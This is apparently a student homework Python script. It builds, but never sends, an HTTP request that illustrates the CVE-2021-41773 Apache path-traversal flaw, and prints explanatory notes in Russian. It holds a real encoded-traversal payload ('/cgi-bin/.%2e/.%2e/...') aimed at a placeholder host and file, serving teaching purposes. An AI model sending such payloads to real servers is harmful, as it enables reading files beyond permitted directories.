"""Offline proof-of-concept model for CVE-2021-41773 (no network traffic)."""

from urllib.parse import urlsplit
from urllib.request import Request


DEMO_HOST = "http://example.invalid"
DEMO_PATH = "/cgi-bin/.%2e/.%2e/.%2e/DEMO_ONLY.txt"


def build_demo_request() -> Request:
    """Prepare a request that illustrates encoded path traversal without sending it."""
    return Request(
        f"{DEMO_HOST}{DEMO_PATH}",
        method="GET",
        headers={"User-Agent": "HW10-Offline-PoC/1.0"},
    )


def main() -> None:
    request = build_demo_request()
    parsed = urlsplit(request.full_url)

    print("CVE-2021-41773 — учебная офлайн-демонстрация")
    print("[SIMULATION] Сформирован HTTP-запрос:")
    print(f"{request.get_method()} {parsed.path} HTTP/1.1")
    print(f"Host: {parsed.netloc}")
    print(f"User-Agent: {request.get_header('User-agent')}")
    print()
    print("[!] Потенциальная атака: обход пути через URL-кодирование сегментов '..'.")
    print("[i] В Apache HTTP Server 2.4.49 при небезопасных настройках")
    print("    такая ошибка могла привести к доступу за пределы разрешённых каталогов.")
    print("[i] Запрос не отправлен. Сервер не проверялся; уязвимость не подтверждена.")


if __name__ == "__main__":
    main()
